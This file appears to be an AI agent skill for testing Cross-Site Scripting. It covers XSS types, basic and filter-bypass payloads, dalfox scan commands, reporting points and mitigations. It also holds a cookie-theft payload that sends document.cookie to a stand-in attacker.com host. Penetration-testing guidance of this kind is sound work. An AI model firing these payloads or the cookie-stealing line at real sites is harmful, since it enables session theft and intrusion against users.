---
name: xss-testing
description: Professional skill for testing Cross-Site Scripting (XSS) attacks
version: 1.0.0
---

# XSS Testing Skills

## Overview

Cross-Site Scripting (XSS) allows attackers to execute malicious JavaScript code in the victim's browser. This skill covers testing methods for Reflected, Stored, and DOM-based XSS.

## XSS Types

### 1. Reflected XSS
- Malicious scripts are passed via URL parameters
- The server directly returns a response containing the script
- Requires the user to click a malicious link

### 2. Stored XSS
- Malicious scripts are stored on the server (database, files, etc.)
- All users accessing the affected page will execute the script
- Has a wider impact scope

### 3. DOM-based XSS
- Improper handling of user input by client-side JavaScript
- Does not involve server-side processing
- Triggered by modifying the DOM structure

## Testing Methods

### Basic Payloads
```javascript
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
<body onload=alert('XSS')>
```

### Bypassing Filters

#### Case Insensitivity Bypass
```javascript
<ScRiPt>alert('XSS')</ScRiPt>
```

#### Encoding Bypass
```javascript
%3Cscript%3Ealert('XSS')%3C/script%3E
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

#### Event Handlers
```javascript
<img src=x onerror=alert(String.fromCharCode(88,83,83))>
<div onmouseover=alert('XSS')>hover</div>
<input onfocus=alert('XSS') autofocus>
```

#### Pseudo-protocols
```javascript
<a href="javascript:alert('XSS')">click</a>
<iframe src="javascript:alert('XSS')">
```

### Advanced Bypass Techniques

#### Using String.fromCharCode
```javascript
<script>alert(String.fromCharCode(88,83,83))</script>
```

#### Using eval and atob
```javascript
<script>eval(atob('YWxlcnQoJ1hTUycp'))</script>
```

#### Using HTML Entities
```javascript
&#60;script&#62;alert('XSS')&#60;/script&#62;
```

## Tool Usage

### dalfox
```bash
# Basic scanning
dalfox url "http://target.com/page?q=test"

# Specifying parameters
dalfox url "http://target.com/page" -d "q=test" -X POST

# Using custom payloads
dalfox url "http://target.com/page?q=test" --custom-payload payloads.txt
```

### Burp Suite
- Use the Intruder module for bulk testing
- Use Repeater for manual testing
- Use Scanner for automatic detection

### Browser Console
- Test DOM-based XSS
- Check the JavaScript execution environment
- Debug payloads

## Verification and Exploitation

### Verification Steps
1. Confirm the payload is executed
2. Check if it is filtered or encoded
3. Test different contexts (HTML, JavaScript, attributes, etc.)
4. Assess impact (cookie theft, session hijacking, etc.)

### Exploitation Scenarios
- Cookie Theft: `<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>`
- Keylogging: Inject keyboard event listeners
- Phishing Attacks: Forge login forms
- Session Hijacking: Obtain user session tokens

## Reporting Points

- XSS Type (Reflected/Stored/DOM)
- Trigger location and parameters
- Complete Proof of Concept (POC)
- Impact assessment
- Remediation suggestions (output encoding, CSP policies, etc.)

## Mitigation Measures

- Input validation and filtering
- Output encoding (HTML, JavaScript, URL)
- Content Security Policy (CSP)
- HttpOnly Cookie flag
- Use secure frameworks and libraries
